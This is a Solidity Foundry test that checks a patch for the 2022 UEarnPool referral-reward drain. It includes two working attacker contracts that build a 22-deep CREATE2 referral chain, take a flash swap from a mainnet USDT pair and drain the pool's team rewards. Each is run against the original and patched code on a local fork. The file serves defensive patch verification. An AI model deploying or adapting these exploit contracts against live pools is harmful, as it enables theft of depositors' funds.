// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the UEarnPool (Nov 2022) team-reward inflation drain.
//
// The fix (patch/fix.diff): getUserLevel() measures an account's team tier by the stakes of
// its direct invitees only (`_directTeamAmount`, kept by _addTeamAmount / _minusTeamAmount)
// instead of `teamAmount`, which replicates every stake into all 20 uplines. Each stake now
// counts toward the tier of exactly one account, whatever order the uplines claim in.
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/UEarnPool.sol) compiled with the on-chain contract's exact compiler settings;
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-11-UEarnPool_exp --match-path test/UEarnPool_patch.sol -vv

interface IUEarnPool {
    function bindInvitor(address invitor) external;
    function stake(uint256 pid, uint256 amount) external;
    function unStake(uint256 index) external;
    function claimTeamReward(address account) external;
    function getUserLevel(address account) external view returns (uint256);
    function getUserInfo(address account) external view returns (
        uint256 amount, bool active, uint256 inviteReward, uint256 teamAccount,
        uint256 teamAmount, uint256 tokenBalance, uint256 tokenAllowance
    );
}

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IPair {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

IUEarnPool constant POOL = IUEarnPool(0x02D841B976298DCd37ed6cC59f75D9Dd39A3690c);
IPair constant PAIR = IPair(0x7EFaEf62fDdCCa950418312c6C91Aef321375A00);
IERC20Like constant USDT = IERC20Like(0x55d398326f99059fF775485246999027B3197955);

/// The helper from test/UEarnPool_exp.sol (one per referral-chain slot).
contract ClaimRewardHelper {
    function bind(address invitor) external {
        POOL.bindInvitor(invitor);
    }

    function stakeAndClaimReward(uint256 amount) external {
        USDT.approve(address(POOL), type(uint256).max);
        POOL.stake(0, amount);
        POOL.claimTeamReward(address(this));
    }

    function withdraw(address receiver) external {
        USDT.transfer(receiver, USDT.balanceOf(address(this)));
    }
}

/// The DeFiHackLabs attack from test/UEarnPool_exp.sol, moved into its own contract so it
/// can run against both versions (same 22-deep chain, same flash swap, same claim loop).
contract UEarnPoolAttacker {
    address[] public contractList;

    function run() external {
        bytes memory bytecode = type(ClaimRewardHelper).creationCode;
        for (uint256 salt = 0; salt < 22; salt++) {
            address a;
            assembly {
                a := create2(0, add(bytecode, 32), mload(bytecode), salt)
            }
            contractList.push(a);
        }
        ClaimRewardHelper(contractList[0]).bind(tx.origin);
        for (uint256 i = 1; i < 22; i++) {
            ClaimRewardHelper(contractList[i]).bind(contractList[i - 1]);
        }
        PAIR.swap(2_420_000 * 1e18, 0, address(this), new bytes(1));
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        uint256 len = contractList.length;
        USDT.transfer(contractList[len - 1], 2_400_000 * 1e18);
        ClaimRewardHelper(contractList[len - 1]).stakeAndClaimReward(2_400_000 * 1e18);
        for (uint256 i = len - 2; i > 4; i--) {
            USDT.transfer(contractList[i], 20_000 * 1e18);
            if (USDT.balanceOf(address(POOL)) < 143_500 * 1e18) {
                USDT.transfer(address(POOL), 143_500 * 1e18 - USDT.balanceOf(address(POOL)));
            }
            ClaimRewardHelper(contractList[i]).stakeAndClaimReward(20_000 * 1e18);
            ClaimRewardHelper(contractList[i]).withdraw(address(this));
        }
        for (uint256 i = 0; i < 5; i++) {
            ClaimRewardHelper(contractList[i]).withdraw(address(this));
        }
        uint256 borrowAmount = 2_420_000 * 1e18;
        USDT.transfer(address(PAIR), borrowAmount * 10_000 / 9975 + 1000);
    }
}

/// The same attack with the claims made top-down (the helper nearest the root first) instead
/// of bottom-up. On the original pool this drains it just the same; it is here to show the fix
/// does not depend on claim order.
contract UEarnPoolTopDownAttacker {
    address[] public contractList;

    function run() external {
        bytes memory bytecode = type(ClaimRewardHelper).creationCode;
        for (uint256 salt = 0; salt < 22; salt++) {
            address a;
            assembly {
                a := create2(0, add(bytecode, 32), mload(bytecode), salt)
            }
            contractList.push(a);
        }
        ClaimRewardHelper(contractList[0]).bind(tx.origin);
        for (uint256 i = 1; i < 22; i++) {
            ClaimRewardHelper(contractList[i]).bind(contractList[i - 1]);
        }
        PAIR.swap(2_420_000 * 1e18, 0, address(this), new bytes(1));
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        uint256 len = contractList.length;
        USDT.transfer(contractList[len - 1], 2_400_000 * 1e18);
        ClaimRewardHelper(contractList[len - 1]).stakeAndClaimReward(2_400_000 * 1e18);
        // top-down: helpers 1 .. len-2 (every upline of the staker except the root helper)
        for (uint256 i = 1; i < len - 1; i++) {
            USDT.transfer(contractList[i], 20_000 * 1e18);
            if (USDT.balanceOf(address(POOL)) < 143_500 * 1e18) {
                USDT.transfer(address(POOL), 143_500 * 1e18 - USDT.balanceOf(address(POOL)));
            }
            ClaimRewardHelper(contractList[i]).stakeAndClaimReward(20_000 * 1e18);
            ClaimRewardHelper(contractList[i]).withdraw(address(this));
        }
        // collect the invite rewards paid to helpers after their own claim
        for (uint256 i = 0; i < len; i++) {
            ClaimRewardHelper(contractList[i]).withdraw(address(this));
        }
        uint256 borrowAmount = 2_420_000 * 1e18;
        USDT.transfer(address(PAIR), borrowAmount * 10_000 / 9975 + 1000);
    }
}

contract UEarnPoolPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x02d841b976298dcd37ed6cc59f75d9dd39a3690c.hex";
    uint256 constant LEVEL3_REWARD = 162_000 * 1e18;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 23_120_167);
        vm.label(address(POOL), "UEarnPool");
        vm.label(address(USDT), "USDT");
        vm.label(address(PAIR), "USDT/BUSD pair");
    }

    function _applyPatch() internal {
        vm.etch(address(POOL), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched pool is drained (same attack, same fork block).
    function test_vulnerable_exploitDrainsPool() public {
        uint256 poolBefore = USDT.balanceOf(address(POOL));
        UEarnPoolAttacker attacker = new UEarnPoolAttacker();
        attacker.run();
        uint256 profit = USDT.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: pool USDT before", poolBefore, 18);
        emit log_named_decimal_uint("vulnerable: pool USDT after", USDT.balanceOf(address(POOL)), 18);
        emit log_named_decimal_uint("vulnerable: attacker profit", profit, 18);
        assertGt(profit, 16_000 * 1e18, "vulnerable pool should pay out phantom team rewards");
    }

    /// The patched pool: the same attack pays one level-3 bonus, cannot repay the flash
    /// swap, and the whole transaction reverts. The pool keeps every USDT.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolBefore = USDT.balanceOf(address(POOL));
        uint256 pairBefore = USDT.balanceOf(address(PAIR));
        UEarnPoolAttacker attacker = new UEarnPoolAttacker();
        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        attacker.run();
        emit log_named_decimal_uint("patched: pool USDT before", poolBefore, 18);
        emit log_named_decimal_uint("patched: pool USDT after", USDT.balanceOf(address(POOL)), 18);
        assertEq(USDT.balanceOf(address(POOL)), poolBefore, "pool must keep its USDT");
        assertEq(USDT.balanceOf(address(PAIR)), pairBefore, "flash pair untouched");
        assertEq(USDT.balanceOf(address(attacker)), 0, "attacker gains nothing");
    }

    /// Control for the top-down variant: on the original pool it drains the pool too.
    function test_vulnerable_topDownClaimsDrainPool() public {
        uint256 poolBefore = USDT.balanceOf(address(POOL));
        UEarnPoolTopDownAttacker attacker = new UEarnPoolTopDownAttacker();
        attacker.run();
        uint256 profit = USDT.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable top-down: pool USDT before", poolBefore, 18);
        emit log_named_decimal_uint("vulnerable top-down: pool USDT after", USDT.balanceOf(address(POOL)), 18);
        emit log_named_decimal_uint("vulnerable top-down: attacker profit", profit, 18);
        assertGt(profit, 0, "top-down order also profits on the original pool");
        assertLt(USDT.balanceOf(address(POOL)), poolBefore, "top-down order also drains the original pool");
    }

    /// The top-down variant against the patched pool: only the staker's direct invitor
    /// (the last helper to claim) reaches a tier, so the flash swap cannot be repaid.
    function test_patched_topDownClaimsBlocked() public {
        _applyPatch();
        uint256 poolBefore = USDT.balanceOf(address(POOL));
        uint256 pairBefore = USDT.balanceOf(address(PAIR));
        UEarnPoolTopDownAttacker attacker = new UEarnPoolTopDownAttacker();
        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        attacker.run();
        assertEq(USDT.balanceOf(address(POOL)), poolBefore, "pool must keep its USDT");
        assertEq(USDT.balanceOf(address(PAIR)), pairBefore, "flash pair untouched");
        assertEq(USDT.balanceOf(address(attacker)), 0, "attacker gains nothing");
    }

    /// One 2.4M stake under a 20-deep line, with the 20 uplines each staking 20k and claiming
    /// in either order (no flash loan, the pool pre-funded so payouts never run short):
    /// exactly one level-3 bonus is paid, to the staker's direct invitor.
    function test_patched_oneTierBonusPerStakeInEitherOrder() public {
        _applyPatch();
        deal(address(USDT), address(POOL), 10_000_000 * 1e18);
        uint256 snap = vm.snapshotState();
        for (uint256 o; o < 2; o++) {
            vm.revertToState(snap);
            bool topDown = o == 1;
            address[22] memory h;
            h[0] = makeAddr("line-root");
            for (uint256 i = 1; i < 22; i++) {
                h[i] = makeAddr(string(abi.encodePacked("line-", vm.toString(i))));
                vm.prank(h[i]);
                POOL.bindInvitor(h[i - 1]);
            }
            _stake(h[21], 2_400_000 * 1e18);
            uint256 paid;
            uint256 nPaid;
            for (uint256 j; j < 20; j++) {
                uint256 k = topDown ? 1 + j : 20 - j;
                _stake(h[k], 20_000 * 1e18);
                uint256 before = USDT.balanceOf(h[k]);
                vm.prank(h[k]);
                POOL.claimTeamReward(h[k]);
                uint256 got = USDT.balanceOf(h[k]) - before;
                if (got > 0) {
                    nPaid++;
                    assertEq(k, 20, "only the staker's direct invitor is paid");
                }
                paid += got;
            }
            emit log_named_string("claim order", topDown ? "top-down" : "bottom-up");
            emit log_named_uint("uplines paid a tier bonus", nPaid);
            emit log_named_decimal_uint("tier bonus paid in total", paid, 18);
            assertEq(nPaid, 1, "one tier bonus per 2.4M stake");
            assertEq(paid, LEVEL3_REWARD, "162,000 USDT in total");
        }
    }

    /// Team rewards still work for honest leaders, in either claim order: a leader whose
    /// invitee stakes 2.4M is paid the level-3 bonus once, the leader's own invitor is not paid
    /// on that same stake (whether it claims before or after), and is paid once its own direct
    /// invitee stakes a fresh 2.4M. Unstaking still pays principal + reward - fee and takes the
    /// volume back out of the invitor's tier.
    function test_patched_teamRewardPaidOncePerVolume() public {
        _applyPatch();
        address root = makeAddr("root");
        address carol = makeAddr("carol");
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        address dave = makeAddr("dave");

        vm.prank(carol);
        POOL.bindInvitor(root);
        vm.prank(alice);
        POOL.bindInvitor(carol);
        vm.prank(bob);
        POOL.bindInvitor(alice);
        vm.prank(dave);
        POOL.bindInvitor(carol);

        _stake(bob, 2_400_000 * 1e18);
        _stake(alice, 20_000 * 1e18);
        _stake(carol, 20_000 * 1e18);
        (,,,, uint256 carolTeam,,) = POOL.getUserInfo(carol);
        assertEq(carolTeam, 2_420_000 * 1e18, "carol's displayed team volume still includes bob's stake");

        // carol claims first: bob's 2.4M is not her direct invitee's stake, so no tier.
        assertEq(POOL.getUserLevel(carol), type(uint256).max, "carol has no direct team volume tier");
        uint256 carolBefore = USDT.balanceOf(carol);
        vm.prank(carol);
        POOL.claimTeamReward(carol);
        assertEq(USDT.balanceOf(carol), carolBefore, "carol not paid on bob's stake (claiming first)");

        // alice, bob's direct invitor, reaches level 3 and is paid once.
        assertEq(POOL.getUserLevel(alice), 3, "alice reaches level 3 on bob's 2.4M");
        uint256 aliceBefore = USDT.balanceOf(alice);
        vm.prank(alice);
        POOL.claimTeamReward(alice);
        assertEq(USDT.balanceOf(alice) - aliceBefore, LEVEL3_REWARD, "alice paid 162,000 USDT");
        aliceBefore = USDT.balanceOf(alice);
        vm.prank(alice);
        POOL.claimTeamReward(alice);
        assertEq(USDT.balanceOf(alice), aliceBefore, "alice cannot claim the same tier twice");

        // carol claims again after alice: still nothing on the same stake.
        carolBefore = USDT.balanceOf(carol);
        vm.prank(carol);
        POOL.claimTeamReward(carol);
        assertEq(USDT.balanceOf(carol), carolBefore, "carol not paid on bob's stake (claiming after)");

        // A fresh 2.4M stake by carol's own invitee qualifies her.
        _stake(dave, 2_400_000 * 1e18);
        assertEq(POOL.getUserLevel(carol), 3, "fresh direct volume counts");
        carolBefore = USDT.balanceOf(carol); // dave's stake paid carol an invite reward
        vm.prank(carol);
        POOL.claimTeamReward(carol);
        assertEq(USDT.balanceOf(carol) - carolBefore, LEVEL3_REWARD, "carol paid 162,000 USDT");

        // Staking principal still unlocks after the pool's duration (pid 0 = 7 days), and the
        // unstaked amount leaves alice's tier volume.
        vm.warp(block.timestamp + 7 days);
        uint256 bobBefore = USDT.balanceOf(bob);
        vm.prank(bob);
        POOL.unStake(0);
        // amount + 4% reward - 3% fee
        assertEq(USDT.balanceOf(bob) - bobBefore, 2_424_000 * 1e18, "bob unstakes principal + reward - fee");
        assertEq(POOL.getUserLevel(alice), type(uint256).max, "bob's stake left alice's tier volume");
    }

    /// A stake made before the upgrade (no direct-volume entry) still unstakes on the patched
    /// pool: the direct-volume subtraction saturates at zero instead of reverting.
    function test_patched_preUpgradeStakeStillUnstakes() public {
        address frank = makeAddr("frank");
        address eve = makeAddr("eve");
        vm.prank(eve);
        POOL.bindInvitor(frank);
        _stake(eve, 100_000 * 1e18); // on the original code
        _applyPatch();
        vm.warp(block.timestamp + 7 days);
        uint256 eveBefore = USDT.balanceOf(eve);
        vm.prank(eve);
        POOL.unStake(0);
        assertEq(USDT.balanceOf(eve) - eveBefore, 101_000 * 1e18, "eve unstakes principal + reward - fee");
        assertEq(POOL.getUserLevel(frank), type(uint256).max, "frank has no tier");
    }

    function _stake(address who, uint256 amount) internal {
        deal(address(USDT), who, USDT.balanceOf(who) + amount);
        vm.startPrank(who);
        USDT.approve(address(POOL), type(uint256).max);
        POOL.stake(0, amount);
        vm.stopPrank();
    }
}
